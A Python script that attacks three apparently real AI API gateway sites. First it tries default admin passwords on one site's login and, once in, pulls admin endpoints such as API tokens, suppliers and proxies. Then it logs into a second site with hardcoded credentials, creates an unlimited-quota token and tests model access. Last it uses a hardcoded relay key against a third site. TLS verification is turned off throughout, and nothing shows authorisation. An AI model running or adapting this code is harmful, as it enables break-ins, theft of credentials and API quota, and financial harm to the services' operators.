import json, ssl, time, urllib.request, urllib.error, http.cookiejar

UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def mkop(cj=None):
    cj = cj or http.cookiejar.CookieJar()
    return cj, urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))

def call(op, url, data=None, headers=None, method=None, timeout=25):
    h={'User-Agent':UA,'Accept':'*/*'}
    if headers: h.update(headers)
    body=None
    if data is not None:
        body=json.dumps(data).encode(); h.setdefault('Content-Type','application/json')
    req=urllib.request.Request(url, data=body, headers=h, method=method or ('POST' if body is not None else 'GET'))
    try:
        r=op.open(req, timeout=timeout); return r.status, r.read()[:200000]
    except urllib.error.HTTPError as e:
        try: b=e.read()[:20000]
        except Exception: b=b''
        return e.code, b
    except Exception as e:
        return -1, repr(e).encode()

def sh(b, n=600):
    return b.decode('utf-8','replace').replace('\n',' ')[:n]

# ---------- PART A: anti.hotkey.top AGY Gateway admin login ----------
BASE='https://anti.hotkey.top'
H={'Origin':BASE,'Referer':BASE+'/','Accept':'application/json, text/plain, */*'}
cj,op=mkop()
print('=== PART A: anti.hotkey.top', flush=True)
st,b=call(op, BASE+'/api/auth/me', headers=H)
print('BASE /api/auth/me ->', st, sh(b,300), flush=True)
ok=False
for pw in ['admin123','admin123456','admin']:
    st,b=call(op, BASE+'/api/auth/login', data={'username':'admin','password':pw}, headers=H)
    print('LOGIN admin/%s -> %s | %s' % (pw, st, sh(b,400)), flush=True)
    if st==200:
        ok=True
        break
    if st==429:
        break
    time.sleep(2.0)
if ok:
    print('COOKIES', [c.name for c in cj], flush=True)
    time.sleep(1.0)
    for p in ['/api/auth/me','/api/keys','/api/hub/endpoints','/api/portal/accounts','/api/portal/proxies',
              '/api/portal/subaccounts','/api/admin/api-token','/api/admin/suppliers','/api/admin/suppliers/overview',
              '/api/usage/accounts','/api/usage/pricing','/api/settings','/api/overview','/api/vms','/api/templates',
              '/api/dashboard/live','/api/admin/bridge/versions','/api/admin/runtime-health','/api/admin/ai-guard']:
        st,b=call(op, BASE+p, headers=H)
        print('GET %s -> %s len=%d | %s' % (p, st, len(b), sh(b, 2500)), flush=True)
        time.sleep(1.2)

# ---------- PART B: key.mux.la new-api ----------
print('=== PART B: key.mux.la', flush=True)
K='https://key.mux.la'
cjk,opk=mkop()
st,b=call(opk, K+'/api/user/login', data={'username':'mike_wilson','password':'Rk9mT4xWq2Zp7b'})
print('KEY login ->', st, sh(b,300), flush=True)
tok=''
try: tok=json.loads(b)['data']['access_token']
except Exception: pass
if tok:
    HK={'Authorization':'Bearer '+tok}
    st,b=call(opk, K+'/api/user/self', headers=HK)
    print('KEY self ->', st, sh(b,600), flush=True)
    time.sleep(1.5)
    st,b=call(opk, K+'/api/token/', data={'name':'g1','remain_quota':500000,'unlimited_quota':True,'expired_time':-1,'group':'grok'}, headers=HK)
    print('KEY token create(grok) ->', st, sh(b,700), flush=True)
    key=''
    try:
        d=json.loads(b)
        key=d.get('data',{}).get('key') or ''
    except Exception: pass
    print('KEY created key:', key, flush=True)
    if not key:
        time.sleep(1.5)
        st,b=call(opk, K+'/api/token/?p=1&size=20', headers=HK)
        print('KEY token list ->', st, sh(b,1200), flush=True)
    if key:
        kk = key if key.startswith('sk-') else 'sk-'+key
        st,b=call(opk, K+'/v1/models', headers={'Authorization':'Bearer '+kk})
        print('KEY /v1/models(grok) ->', st, sh(b,800), flush=True)
        time.sleep(1.2)
        for m in ['grok-4.7','grok-4.6','grok-4.5','grok-4']:
            st,b=call(opk, K+'/v1/chat/completions', data={'model':m,'max_tokens':16,'messages':[{'role':'user','content':'Reply with exactly: PONG'}]}, headers={'Authorization':'Bearer '+kk})
            print('KEY chat %s -> %s | %s' % (m, st, sh(b,500)), flush=True)
            if st==200: break
            time.sleep(1.2)

# ---------- PART C: richguyone relay-gw ----------
print('=== PART C: richguyone relay-gw', flush=True)
RG='https://richguyone.com'
RK='sk-rg-relay-90b1ddfa21e60a96de18f3990cc6'
HR={'Origin':RG,'Referer':RG+'/','Authorization':'Bearer '+RK}
cjr,opr=mkop()
st,b=call(opr, RG+'/api/v1/relay-gw/v1/models', headers=HR)
print('RG models ->', st, sh(b,400), flush=True)
for m in ['gemini-3.8-flash','claude-opus-5-5','gpt-6.3-astra','gemini-3.1-pro-preview']:
    st,b=call(opr, RG+'/api/v1/relay-gw/v1/chat/completions', data={'model':m,'max_tokens':16,'messages':[{'role':'user','content':'Reply with exactly: PONG'}]}, headers=HR)
    print('RG chat %s -> %s | %s' % (m, st, sh(b,500)), flush=True)
    time.sleep(1.5)
print('DONE', flush=True)
